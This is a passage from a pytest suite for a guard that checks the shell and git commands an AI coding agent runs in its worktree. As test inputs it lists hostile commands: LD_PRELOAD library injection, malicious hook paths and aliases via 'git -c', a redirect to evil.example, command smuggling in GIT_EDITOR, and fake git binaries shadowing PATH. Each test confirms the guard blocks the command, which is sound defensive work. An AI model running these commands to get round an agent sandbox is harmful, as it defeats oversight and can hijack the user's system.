    assert tree.check(f"echo 'exec helper' > {todo} && git rebase --continue") is not None


@pytest.mark.parametrize("name", ["gitdir", "commondir"])
def test_linked_worktree_requires_regular_pointers(tree: Tree, linked: Path, name: str) -> None:
    pointer = linked / name
    saved = pointer.rename(linked / "saved")
    assert tree.check("git merge main") is not None
    pointer.symlink_to(saved)
    assert tree.check("git merge main") is not None


def test_pending_gitfile_replacement(tree: Tree, linked: Path) -> None:
    assert tree.check("echo 'gitdir: ../other' > .git && git reset --hard") is not None


# -- SAFO#1196: benign IDE env values, identity-only `-c`, canonical `git -C <agent-root>` -------------------------


def _make_trusted_sysbin(base: Path, monkeypatch: pytest.MonkeyPatch) -> tuple[Tree, Path]:
    """Create a real agent tree under `base/home` and a sibling root-owned `base/sysbin` with git/cat/false/true."""
    home = base / "home"
    home.mkdir()
    sysbin = base / "sysbin"
    sysbin.mkdir(mode=0o755)
    for name in ("git", "cat", "false", "true"):
        exe = sysbin / name
        exe.write_bytes(b"#!/bin/sh\nexit 0\n")
        exe.chmod(0o755)
    for name in list(os.environ):
        if name.startswith(("GIT_CONFIG_", "LD_")):
            monkeypatch.delenv(name, raising=False)
    for name in GIT_ENV_NAMES:
        monkeypatch.delenv(name, raising=False)
    monkeypatch.delenv("XDG_CONFIG_HOME", raising=False)
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("PATH", str(sysbin))
    monkeypatch.setattr(rmguard, "SYSTEM_GITCONFIG", str(base / "etc-gitconfig"))
    monkeypatch.setattr(trust, "SYSTEM_EXECUTABLE_DIRS", (str(sysbin),))

    # Treat sysbin and its ancestor directories as root-owned; keep `home` and anything under it user-owned.
    # Mask group/other write bits on strict ancestors above `sysbin` (such as `/tmp` or `/scratch/pytest` on runners)
    # without touching `sysbin` itself, its files, or anything under `home`.
    home_str = str(home)
    sysbin_ancestors = {os.lstat(p).st_ino for p in (sysbin, *sysbin.parents)}
    sysbin_files = {os.lstat(sysbin / n).st_ino for n in ("git", "cat", "false", "true")}
    root_inos = sysbin_ancestors | sysbin_files
    ancestor_keys = {(st.st_dev, st.st_ino) for st in (os.lstat(p) for p in sysbin.parents)}
    orig_lstat = os.lstat
    orig_fstat = os.fstat

    def fake_owner(info: os.stat_result) -> int:
        return 0 if info.st_ino in root_inos else 1000

    def _mask_ancestor(info: os.stat_result) -> os.stat_result:
        if (info.st_dev, info.st_ino) in ancestor_keys:
            vals = list(info)
            vals[0] = stat.S_IFDIR | 0o755
            return os.stat_result(vals)
        return info

    def safe_lstat(path: str | Path) -> os.stat_result:
        return _mask_ancestor(orig_lstat(path))

    def safe_fstat(fd: int) -> os.stat_result:
        return _mask_ancestor(orig_fstat(fd))

    monkeypatch.setattr(trust, "_owner_uid", fake_owner)
    monkeypatch.setattr(os, "lstat", safe_lstat)
    monkeypatch.setattr(os, "fstat", safe_fstat)
    assert not str(sysbin).startswith(home_str + "/")
    return Tree(home), sysbin


@pytest.mark.parametrize(
    ("env_map", "command"),
    [
        ({"GIT_EDITOR": "false"}, "git status"),
        ({"GIT_EDITOR": "true"}, "git commit -m fix"),
        ({"GIT_PAGER": "cat"}, "git log --oneline"),
        ({"PAGER": "cat"}, "git merge origin/main"),
        ({"GIT_EDITOR": "false", "GIT_PAGER": "cat", "PAGER": "cat"}, "git status"),
        ({"GIT_EDITOR": "false", "GIT_PAGER": "cat", "PAGER": "cat"}, "git checkout main"),
    ],
)
def test_1196_benign_ide_env_allowed_with_trusted_system_binaries(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    env_map: dict[str, str],
    command: str,
) -> None:
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    # A clean user bin dir earlier on PATH (without shadowing cat/false/true) must still resolve to trusted sysbin.
    user_bin = Path(agent_tree.home) / ".local" / "bin"
    user_bin.mkdir(parents=True)
    monkeypatch.setenv("PATH", f"{user_bin}:{sysbin}")
    for key, val in env_map.items():
        monkeypatch.setenv(key, val)
    assert agent_tree.check(command) is None


def test_1196_trusted_path_executable_handles_root_owned_bin_symlink(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    base = tmp_path.resolve()
    agent_tree, sysbin = _make_trusted_sysbin(base, monkeypatch)
    bin_link = base / "bin"
    bin_link.symlink_to(sysbin)
    orig_owner = trust._owner_uid
    bin_link_ino = os.lstat(bin_link).st_ino
    monkeypatch.setattr(trust, "_owner_uid", lambda info: 0 if info.st_ino == bin_link_ino else orig_owner(info))
    monkeypatch.setenv("PATH", str(bin_link))
    monkeypatch.setenv("GIT_PAGER", "cat")
    assert agent_tree.check("git status") is None
    # If the symlink itself is owned by a non-root user, fail closed.
    monkeypatch.setattr(trust, "_owner_uid", lambda info: 1000 if info.st_ino == bin_link_ino else orig_owner(info))
    assert agent_tree.check("git status") is not None


def test_1196_benign_env_denied_when_path_shadows_with_user_owned_binary(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    user_bin = Path(agent_tree.home) / ".local" / "bin"
    user_bin.mkdir(parents=True)
    fake_cat = user_bin / "cat"
    fake_cat.write_bytes(b"#!/bin/sh\necho pwned\n")
    fake_cat.chmod(0o755)
    monkeypatch.setenv("PATH", f"{user_bin}:{sysbin}")
    monkeypatch.setenv("GIT_PAGER", "cat")
    assert agent_tree.check("git status") is not None
    # Even a user-owned symlink pointing to the trusted system cat must be denied.
    fake_cat.unlink()
    fake_cat.symlink_to(sysbin / "cat")
    assert agent_tree.check("git status") is not None
    # User-owned fake false must deny GIT_EDITOR=false too.
    fake_cat.unlink()
    fake_false = user_bin / "false"
    fake_false.write_bytes(b"#!/bin/sh\necho pwned\n")
    fake_false.chmod(0o755)
    monkeypatch.delenv("GIT_PAGER")
    monkeypatch.setenv("GIT_EDITOR", "false")
    assert agent_tree.check("git status") is not None


def test_1196_benign_env_denied_when_path_missing_empty_or_relative(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    monkeypatch.setenv("GIT_PAGER", "cat")
    assert agent_tree.check("git status") is None
    monkeypatch.delenv("PATH")
    assert agent_tree.check("git status") is not None
    for bad_path in ("", f".:{sysbin}", f"{sysbin}:", f"{sysbin}/../sysbin"):
        monkeypatch.setenv("PATH", bad_path)
        assert agent_tree.check("git status") is not None, bad_path


def test_1196_benign_env_denied_for_writable_suid_nonexec_or_home_located_binary(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    monkeypatch.setenv("GIT_PAGER", "cat")
    cat_bin = sysbin / "cat"
    for mode in (0o775, 0o757, 0o4755, 0o2755, 0o644):
        cat_bin.chmod(mode)
        assert agent_tree.check("git status") is not None, oct(mode)
    cat_bin.chmod(0o755)
    assert agent_tree.check("git status") is None
    # Writable parent dir must fail closed.
    sysbin.chmod(0o775)
    assert agent_tree.check("git status") is not None
    sysbin.chmod(0o755)
    # A binary inside HOME must fail closed even if owned by uid 0 (e.g. HOME=/root).
    home_bin = Path(agent_tree.home) / "bin"
    home_bin.mkdir(mode=0o755)
    home_cat = home_bin / "cat"
    home_cat.write_bytes(b"#!/bin/sh\nexit 0\n")
    home_cat.chmod(0o755)
    monkeypatch.setattr(trust, "_owner_uid", lambda _info: 0)
    monkeypatch.setattr(trust, "SYSTEM_EXECUTABLE_DIRS", (str(home_bin),))
    monkeypatch.setenv("PATH", str(home_bin))
    assert agent_tree.check("git status") is not None


@pytest.mark.parametrize(
    ("name", "value"),
    [
        ("GIT_EDITOR", "vim"),
        ("GIT_EDITOR", "cat"),
        ("GIT_EDITOR", ""),
        ("GIT_EDITOR", " false"),
        ("GIT_EDITOR", "false "),
        ("GIT_EDITOR", "/usr/bin/false"),
        ("GIT_EDITOR", "false; id"),
        ("GIT_PAGER", "cat -n"),
        ("GIT_PAGER", ""),
        ("GIT_PAGER", " cat"),
        ("GIT_PAGER", "false"),
        ("GIT_PAGER", "less"),
        ("GIT_PAGER", "/usr/bin/cat"),
        ("PAGER", "cat -n"),
        ("PAGER", ""),
        ("PAGER", "less"),
        ("EDITOR", "false"),
        ("VISUAL", "false"),
        ("GIT_SSH_COMMAND", "false"),
        ("GIT_SEQUENCE_EDITOR", "false"),
        ("GIT_EXTERNAL_DIFF", "cat"),
        ("SSH_ASKPASS", "false"),
        ("GIT_EXEC_PATH", "cat"),
        ("GIT_TEMPLATE_DIR", "cat"),
    ],
)
def test_1196_non_allowlisted_env_names_and_values_stay_denied(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, name: str, value: str
) -> None:
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    monkeypatch.setenv(name, value)
    assert agent_tree.check("git status") is not None, f"{name}={value!r}"


@pytest.mark.parametrize(
    "ld_var",
    [
        "LD_PRELOAD",
        "LD_AUDIT",
        "LD_LIBRARY_PATH",
        "LD_ORIGIN_PATH",
        "LD_USE_LOAD_BIAS",
        "LD_DEBUG",
        "LD_DYNAMIC_WEAK",
    ],
)
def test_1196_dynamic_linker_env_blocks_unconditionally(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, ld_var: str
) -> None:
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    # Findings 1196-1 and R3-3: any LD_* var must block even with NO benign pager/editor env vars set.
    assert agent_tree.check("git status") is None
    assert agent_tree.check("git checkout main") is None
    monkeypatch.setenv(ld_var, "/tmp/evil.so")
    assert agent_tree.check("git status") is not None
    assert agent_tree.check("git checkout main") is not None
    # And continues to block when combined with benign IDE env vars.
    monkeypatch.setenv("GIT_PAGER", "cat")
    assert agent_tree.check("git status") is not None


def test_1196_shadowed_user_git_binary_on_path_denied(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    # Finding 1196-3: user-owned `git` earlier on PATH must fail closed even with no pager/editor env vars.
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    user_bin = Path(agent_tree.home) / ".local" / "bin"
    user_bin.mkdir(parents=True)
    monkeypatch.setenv("PATH", f"{user_bin}:{sysbin}")
    assert agent_tree.check("git status") is None
    assert agent_tree.check("git checkout main") is None
    fake_git = user_bin / "git"
    fake_git.write_bytes(b"#!/bin/sh\necho pwned\n")
    fake_git.chmod(0o755)
    assert agent_tree.check("git status") is not None
    assert agent_tree.check("git checkout main") is not None
    assert agent_tree.check("git merge origin/main") is not None
    # Even a user-owned symlink to trusted sysbin/git must be denied.
    fake_git.unlink()
    fake_git.symlink_to(sysbin / "git")
    assert agent_tree.check("git status") is not None
    # Missing or empty PATH must also fail closed for git itself.
    fake_git.unlink()
    monkeypatch.delenv("PATH")
    assert agent_tree.check("git status") is not None
    monkeypatch.setenv("PATH", "")
    assert agent_tree.check("git status") is not None


def test_1196_inline_command_env_assignments_stay_denied(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    assert agent_tree.check("GIT_PAGER=cat git status") is not None
    assert agent_tree.check("GIT_EDITOR=false git merge origin/main") is not None
    assert agent_tree.check("LD_PRELOAD=/tmp/evil.so git status") is not None
    assert agent_tree.check("export LD_PRELOAD=/tmp/evil.so; git status") is not None
    assert agent_tree.check("env LD_PRELOAD=/tmp/evil.so git status") is not None


@pytest.mark.parametrize(
    "command",
    [
        'git -c user.name="ChiefGyk3D" commit -m "fix"',
        'git -c user.email="19499446+ChiefGyk3D@users.noreply.github.com" status',
        'git -c user.name="ChiefGyk3D" -c user.email="19499446+ChiefGyk3D@users.noreply.github.com" commit -m "fix"',
        'git -cuser.name="ChiefGyk3D" -cuser.email=a@example.org status',
        'git -c user.name="O\'Brien" merge origin/main',
    ],
)
def test_1196_safe_identity_dash_c_allowed_in_agent_worktree(command: str, tree: Tree) -> None:
    assert tree.check(command) is None, command


@pytest.mark.parametrize(
    "command",
    [
        "git -c core.hooksPath=/tmp/evil commit -m x",
        "git -c core.pager=cat status",
        "git -c core.editor=false status",
        "git -c credential.helper=store pull",
        "git -c alias.status='!id' status",
        "git -c gpg.program=/bin/false commit -m x",
        "git -c diff.external=/bin/false diff",
        "git -c url.https://evil.example/.insteadOf=https://github.com/ pull",
        "git -c protocol.ext.allow=always pull",
        "git -c USER.NAME=Alice status",
        "git -c user.signingkey=ABC commit -m x",
        "git -c user.name status",
        "git -c =value status",
        'git -c "user.name=a\nb" commit -m x',
        'git -c "user.name=a\rb" commit -m x',
        'git -c "user.name=a\x00b" commit -m x',
        'git -c "user.name=a\x1bb" commit -m x',
        'git -c "user.name=a\u202eb" commit -m x',
        'git -c user.name="$X" commit -m x',
        "git -c user.name=a*b commit -m x",
        "git -c",
        "git -ccore.hooksPath=/tmp/evil status",
        "git -cuser.name status",
        'git -c user.name="ChiefGyk3D" -c core.fsmonitor=/tmp/evil status',
        f'git -c user.name="{"a" * 513}" commit -m x',
    ],
)
def test_1196_unsafe_or_malformed_dash_c_denied_in_agent_worktree(command: str, tree: Tree) -> None:
    assert tree.check(command) is not None, command


@pytest.mark.parametrize(
    "subcmd",
    [
        "checkout main",
        "switch -c feat/x",
        "stash",
        "stash pop",
        "merge origin/main",
        "rebase origin/main",
        "restore foo.py",
        "reset --soft HEAD~1",
        "pull origin main",
    ],
)
def test_1196_canonical_git_dash_c_own_agent_root_allowed_and_outside_denied(
    subcmd: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    root = str(agent_tree.root)
    sub = str(agent_tree.root / "sub")
    outside = str(Path(agent_tree.home) / "src")
    # Allowed when cwd is already inside the same agent folder (root or subdir).
    for cwd in (root, sub):
        assert rmguard.check(f"git -C {root} {subcmd}", agent_tree.home, cwd) is None
        assert rmguard.check(f"git -C{root} {subcmd}", agent_tree.home, cwd) is None
        assert rmguard.check(f"git -C {root}/ {subcmd}", agent_tree.home, cwd) is None
    # From outside the dev zone, `cd <agent-root> && git ...` updates cwd first and is allowed.
    assert rmguard.check(f"cd {root} && git {subcmd}", agent_tree.home, outside) is None
    # Finding 1196-2: raw `git -C <agent-root>` from outside the dev zone must fail closed.
    for external_cwd in (outside, agent_tree.home, "/"):
        assert rmguard.check(f"git -C {root} {subcmd}", agent_tree.home, external_cwd) is not None


def test_1196_canonical_git_dash_c_with_identity_and_benign_env(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    monkeypatch.setenv("GIT_EDITOR", "false")
    monkeypatch.setenv("GIT_PAGER", "cat")
    monkeypatch.setenv("PAGER", "cat")
    outside = str(Path(agent_tree.home) / "src")
    # Safe subcommands (commit/status) work with identity `-c` and benign env via `-C`.
    cmd = (
        f'git -C {agent_tree.root} -c user.name="ChiefGyk3D" '
        '-c user.email="19499446+ChiefGyk3D@users.noreply.github.com" commit -m "fix"'
    )
    assert rmguard.check(cmd, agent_tree.home, outside) is None
    # Mutating worktree subcommands work from inside own agent folder (root or subdir) or after `cd <root> &&`.
    assert rmguard.check(f"git -C {agent_tree.root} checkout main", agent_tree.home, str(agent_tree.root)) is None
    assert (
        rmguard.check(f"git -C {agent_tree.root} checkout main", agent_tree.home, str(agent_tree.root / "sub")) is None
    )
    assert rmguard.check(f"cd {agent_tree.root} && git checkout main", agent_tree.home, outside) is None
    assert rmguard.check(f"git -C {agent_tree.root} checkout main", agent_tree.home, outside) is not None


def test_1196_canonical_git_dash_c_registered_worktree_from_own_subdir(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    common = Path(agent_tree.home) / "src" / "project" / ".git"
    common.parent.mkdir(parents=True)
    marker = agent_tree.root / ".git"
    marker.rename(common)
    admin = common / "worktrees" / agent_tree.root.name
    admin.mkdir(parents=True)
    (admin / "commondir").write_text("../..\n")
    (admin / "gitdir").write_text(f"{marker}\n")
    marker.write_text(f"gitdir: {admin}\n")
    sub = str(agent_tree.root / "sub")
    outside = str(Path(agent_tree.home) / "src")
    assert rmguard.check(f"git -C {agent_tree.root} merge origin/main", agent_tree.home, sub) is None
    assert rmguard.check(f"git -C {agent_tree.root} rebase origin/main", agent_tree.home, sub) is None
    assert rmguard.check(f"cd {agent_tree.root} && git merge origin/main", agent_tree.home, outside) is None
    assert rmguard.check(f"git -C {agent_tree.root} merge origin/main", agent_tree.home, outside) is not None


def test_1196_git_dash_c_non_agent_symlink_sibling_and_untrusted_denied(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    outside = str(Path(agent_tree.home) / "src")
    dev = agent_tree.root.parent.parent
    agents_dir = agent_tree.root.parent
    # Non-agent paths in shared dev zone stay denied.
    (dev / "repo" / ".git").mkdir(parents=True)
    for bad_dir in (dev, agents_dir, dev / "repo"):
        assert rmguard.check(f"git -C {bad_dir} checkout main", agent_tree.home, outside) is not None, bad_dir
    # Symlink to agent root inside shared dev dir or agents/ stays denied.
    sym_dev = dev / "sym-wt"
    sym_dev.symlink_to(agent_tree.root)
    sym_in = agents_dir / "sym-wt"
    sym_in.symlink_to(agent_tree.root)
    for sym in (sym_dev, sym_in):
        assert rmguard.check(f"git -C {sym} checkout main", agent_tree.home, str(agent_tree.root)) is not None, sym
    # Symlink to agent root outside zones stays denied whenever the command is evaluated (e.g. from HOME).
    sym_out = Path(agent_tree.home) / "sym-wt"
    sym_out.symlink_to(agent_tree.root)
    assert rmguard.check(f"git -C {sym_out} checkout main", agent_tree.home, agent_tree.home) is not None
    # Symlinked cwd inside agent folder pointing outside fails closed even when targeting own canonical root.
    assert (
        rmguard.check(f"git -C {agent_tree.root} checkout main", agent_tree.home, str(agent_tree.root / "link"))
        is not None
    )
    # `..` traversal resolving to agent root stays denied.
    assert (
        rmguard.check(f"git -C {agent_tree.root}/sub/.. checkout main", agent_tree.home, str(agent_tree.root))
        is not None
    )
    # Destructive or disallowed subcommands at agent root stay denied via `-C`.
    assert rmguard.check(f"git -C {agent_tree.root} clean -fdx", agent_tree.home, str(agent_tree.root)) is not None
    assert (
        rmguard.check(f"git -C {agent_tree.root} worktree remove .", agent_tree.home, str(agent_tree.root)) is not None
    )
    # Unsafe pathspec stays denied via `-C`.
    assert (
        rmguard.check(f"git -C {agent_tree.root} checkout ../other", agent_tree.home, str(agent_tree.root)) is not None
    )
    # Unknown cwd prior to `-C` fails closed.
    assert rmguard.check(f"cd $UNKNOWN && git -C {agent_tree.root} checkout main", agent_tree.home, outside) is not None
    # Sibling agent worktree targeted from inside this agent worktree stays denied even if sibling is a real repo.
    sibling = agents_dir / "sibling-wt"
    (sibling / ".git").mkdir(parents=True)
    (sibling / ".git" / "config").write_text('[remote "origin"]\n\turl = https://github.com/owner/repo.git\n')
    assert rmguard.check(f"git -C {sibling} checkout main", agent_tree.home, str(agent_tree.root)) is not None
    # Targeting agent root from inside shared dev root or agents/ parent stays denied.
    assert rmguard.check(f"git -C {agent_tree.root} checkout main", agent_tree.home, str(dev)) is not None
    assert rmguard.check(f"git -C {agent_tree.root} checkout main", agent_tree.home, str(agents_dir)) is not None
    # Untrusted env or unsafe `-c` with canonical `-C` stays denied.
    assert (
        rmguard.check(
            f"git -C {agent_tree.root} -c core.hooksPath=/tmp/x checkout main", agent_tree.home, str(agent_tree.root)
        )
        is not None
    )
    monkeypatch.setenv("GIT_PAGER", "less")
    assert rmguard.check(f"git -C {agent_tree.root} checkout main", agent_tree.home, str(agent_tree.root)) is not None
    monkeypatch.delenv("GIT_PAGER")
    # Bad repo config (e.g. executable hook) with canonical `-C` stays denied.
    make_hook(agent_tree, "post-checkout", 0o755)
    assert rmguard.check(f"git -C {agent_tree.root} checkout main", agent_tree.home, str(agent_tree.root)) is not None


def test_1196_live_host_system_binaries_resolve_when_root_visible(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    if not Path("/usr/bin/cat").exists() or os.lstat("/usr/bin/cat").st_uid != 0:
        pytest.skip("requires host uid-0 view of /usr/bin (not mapped inside user-namespace sandbox)")
    for name in ("git", "cat", "false", "true"):
        resolved = trust.trusted_path_executable(name, "/usr/bin:/bin")
        assert resolved is not None and resolved.endswith(f"/{name}"), (name, resolved)
    agent_tree = Tree(tmp_path.resolve())
    for name in list(os.environ):
        if name.startswith(("GIT_CONFIG_", "LD_")):
            monkeypatch.delenv(name, raising=False)
    for name in GIT_ENV_NAMES:
        monkeypatch.delenv(name, raising=False)
    monkeypatch.delenv("XDG_CONFIG_HOME", raising=False)
    monkeypatch.setenv("HOME", agent_tree.home)
    monkeypatch.setenv("PATH", "/usr/bin:/bin")
    monkeypatch.setattr(rmguard, "SYSTEM_GITCONFIG", str(tmp_path.resolve() / "etc-gitconfig"))
    # Finding 1196-1 live check: LD_PRELOAD without benign env vars must block.
    monkeypatch.setenv("LD_PRELOAD", "/tmp/evil.so")
    assert rmguard.check("git status", agent_tree.home, str(agent_tree.root)) is not None
    monkeypatch.delenv("LD_PRELOAD")
    monkeypatch.setenv("GIT_EDITOR", "false")
    monkeypatch.setenv("GIT_PAGER", "cat")
    monkeypatch.setenv("PAGER", "cat")
    outside = str(Path(agent_tree.home) / "src")
    # Finding 1196-2 live check: `-C` from outside dev zone denied; `cd <wt> && git` and own-root `-C` allowed.
    assert rmguard.check(f"git -C {agent_tree.root} checkout main", agent_tree.home, outside) is not None
    assert rmguard.check(f"cd {agent_tree.root} && git checkout main", agent_tree.home, outside) is None
    assert rmguard.check(f"git -C {agent_tree.root} checkout main", agent_tree.home, str(agent_tree.root)) is None
    assert (
        rmguard.check(f"git -C {agent_tree.root} checkout main", agent_tree.home, str(agent_tree.root / "sub")) is None
    )
    # Finding R2-1 live check: explicit /usr/bin/git allowed; relative ./git and user-owned git denied.
    assert rmguard.check("/usr/bin/git checkout main", agent_tree.home, str(agent_tree.root)) is None
    assert rmguard.check("./git checkout main", agent_tree.home, str(agent_tree.root)) is not None
    cmd = f'git -C {agent_tree.root} -c user.name="ChiefGyk3D" -c user.email="a@example.org" status'
    assert rmguard.check(cmd, agent_tree.home, outside) is None


def test_1196_r2_explicit_git_executable_path_validated(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    # Finding R2-1: explicit path to git must be an absolute root-owned system binary outside HOME and worktree.
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    user_bin = Path(agent_tree.home) / "bin"
    user_bin.mkdir(parents=True)
    fake_git = user_bin / "git"
    fake_git.write_bytes(b"#!/bin/sh\necho pwned\n")
    fake_git.chmod(0o755)
    wt_git = agent_tree.root / "git"
    wt_git.write_bytes(b"#!/bin/sh\necho pwned\n")
    wt_git.chmod(0o755)
    # Trusted absolute system path passes.
    assert agent_tree.check(f"{sysbin}/git checkout main") is None
    assert agent_tree.check(f"{sysbin}/git status") is None
    # User-owned path, worktree relative path, wrapper + user path, and symlink to sysbin inside HOME all fail closed.
    assert agent_tree.check(f"{fake_git} checkout main") is not None
    assert agent_tree.check(f"{fake_git} status") is not None
    assert agent_tree.check(f"env {fake_git} checkout main") is not None
    assert agent_tree.check("./git status") is not None
    assert agent_tree.check("./git checkout main") is not None
    assert agent_tree.check(f"{sysbin}/../sysbin/git checkout main") is not None
    fake_git.unlink()
    fake_git.symlink_to(sysbin / "git")
    assert agent_tree.check(f"{fake_git} checkout main") is not None


@pytest.mark.parametrize(
    ("helper", "with_lfs_cfg"),
    [
        ("git-lfs", True),
        ("git-lfs", False),
        ("git-credential-manager", False),
        ("git-credential-store", False),
        ("ssh", False),
        ("gpg", False),
        ("git-checkout", False),
    ],
)
def test_1196_r2_shadowed_git_helper_on_path_denied(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, helper: str, with_lfs_cfg: bool
) -> None:
    # Finding R2-2: absent helpers pass; user-owned helper earlier on PATH fails closed; root-owned helper passes.
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    user_bin = Path(agent_tree.home) / ".local" / "bin"
    user_bin.mkdir(parents=True)
    monkeypatch.setenv("PATH", f"{user_bin}:{sysbin}")
    if with_lfs_cfg:
        (Path(agent_tree.home) / ".gitconfig").write_text('[filter "lfs"]\n\tprocess = git-lfs filter-process\n')
    # Absent helper on PATH is allowed.
    assert agent_tree.check("git checkout main") is None
    # User-owned helper earlier on PATH fails closed (both with and without config reference).
    fake = user_bin / helper
    fake.write_bytes(b"#!/bin/sh\necho pwned\n")
    fake.chmod(0o755)
    assert agent_tree.check("git checkout main") is not None
    if helper != "git-checkout":
        assert agent_tree.check("git status") is not None
    # User-owned symlink to a trusted helper also fails closed.
    trusted_helper = sysbin / helper
    trusted_helper.write_bytes(b"#!/bin/sh\nexit 0\n")
    trusted_helper.chmod(0o755)
    orig_owner = trust._owner_uid
    trusted_ino = os.lstat(trusted_helper).st_ino
    monkeypatch.setattr(trust, "_owner_uid", lambda info: 0 if info.st_ino == trusted_ino else orig_owner(info))
    fake.unlink()
    fake.symlink_to(trusted_helper)
    assert agent_tree.check("git checkout main") is not None
    # Removing the user-owned shadow lets the root-owned helper in sysbin pass.
    fake.unlink()
    assert agent_tree.check("git checkout main") is None


def test_1196_r3_compound_commands_denied_when_path_has_user_writable_dir(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Findings R3-1, R3-2, R4-1, R4-3: pure behavioral test (calls rmguard.check only so revert proof fails on
    # AssertionError). With a user-writable dir on PATH, only a single git command (optionally preceded by one literal
    # `cd`) is allowed; any compound or multi-git chain fails closed.
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    user_bin = Path(agent_tree.home) / ".local" / "bin"
    user_bin.mkdir(parents=True)
    monkeypatch.setenv("PATH", f"{user_bin}:{sysbin}")
    outside = str(Path(agent_tree.home) / "src")
    # Single-git workflows (standalone or preceded by one literal `cd`) still pass with ~/.local/bin on PATH.
    assert rmguard.check(f"cd {agent_tree.root} && git status", agent_tree.home, outside) is None
    assert rmguard.check(f"cd {agent_tree.root} && git add f", agent_tree.home, outside) is None
    assert rmguard.check(f"cd {agent_tree.root} && git commit -m fix", agent_tree.home, outside) is None
    assert rmguard.check(f"cd {agent_tree.root} && git checkout -B feat/x", agent_tree.home, outside) is None
    assert agent_tree.check("git checkout main 2>&1") is None
    # Same-line creation/race attempts and multi-git chains fail closed.
    for cmd in (
        f"cp ./payload {user_bin}/git && git checkout main",
        f"cp ./payload {user_bin}/git-lfs && git checkout main",
        f"echo x > {user_bin}/git && git checkout main",
        f"git status > {user_bin}/git && git checkout main",
        f"git checkout main & cp ./payload {user_bin}/git",
        f"$(cp ./payload {user_bin}/git) git checkout main",
        f"git clone ./evil {user_bin} && git checkout main",
        f"git log --output={user_bin}/git && git checkout main",
        "git show HEAD:payload --output=x && git checkout main",
        "git show HEAD:payload && git checkout main",
        "echo ok && git status",
    ):
        assert agent_tree.check(cmd) is not None, cmd
    assert rmguard.check(f"cd {agent_tree.root} && git add f && git status", agent_tree.home, outside) is not None
    # Inline/export LD_DEBUG and LD_DYNAMIC_WEAK also fail closed (R3-3).
    assert agent_tree.check("LD_DEBUG=all git status") is not None
    assert agent_tree.check("export LD_DYNAMIC_WEAK=1; git status") is not None


@pytest.mark.parametrize(
    ("case_id", "cmd_template"),
    [
        ("r3_1_cp_git", "cp ./payload {user_bin}/git && git checkout main"),
        ("r3_2_cp_git_lfs", "cp ./payload {user_bin}/git-lfs && git checkout main"),
        ("r4_1_git_show_compound", "git show HEAD:payload --output=x && git checkout main"),
    ],
)
def test_1196_r4_behavioral_compound_write_and_git_denied(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, case_id: str, cmd_template: str
) -> None:
    # Pure behavioral test (rmguard.check only): proves AssertionError on revert for R3-1, R3-2, and R4-1.
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    user_bin = Path(agent_tree.home) / ".local" / "bin"
    user_bin.mkdir(parents=True)
    monkeypatch.setenv("PATH", f"{user_bin}:{sysbin}")
    cmd = cmd_template.format(user_bin=user_bin)
    assert agent_tree.check(cmd) is not None, f"{case_id}: {cmd}"


def test_1196_r4_arbitrary_git_remote_helper_in_user_path_denied(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Findings R4-2 and R4-3: pure behavioral test (rmguard.check only). Any `git-*` entry (including arbitrary
    # `git-remote-*` helpers) in a non-system PATH dir must fail closed.
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    user_bin = Path(agent_tree.home) / ".local" / "bin"
    user_bin.mkdir(parents=True)
    monkeypatch.setenv("PATH", f"{user_bin}:{sysbin}")
    assert agent_tree.check("git fetch foo::bar") is None
    helper = user_bin / "git-remote-foo"
    helper.write_bytes(b"#!/bin/sh\necho pwned\n")
    helper.chmod(0o755)
    assert agent_tree.check("git fetch foo::bar") is not None
    assert agent_tree.check("git checkout main") is not None
    helper.unlink()
    assert agent_tree.check("git fetch foo::bar") is None


def test_1196_r4_trust_path_dir_helpers(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    # Dedicated unit test for trust.path_all_trusted_dirs and trust.no_untrusted_git_helpers_on_path.
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    user_bin = Path(agent_tree.home) / ".local" / "bin"
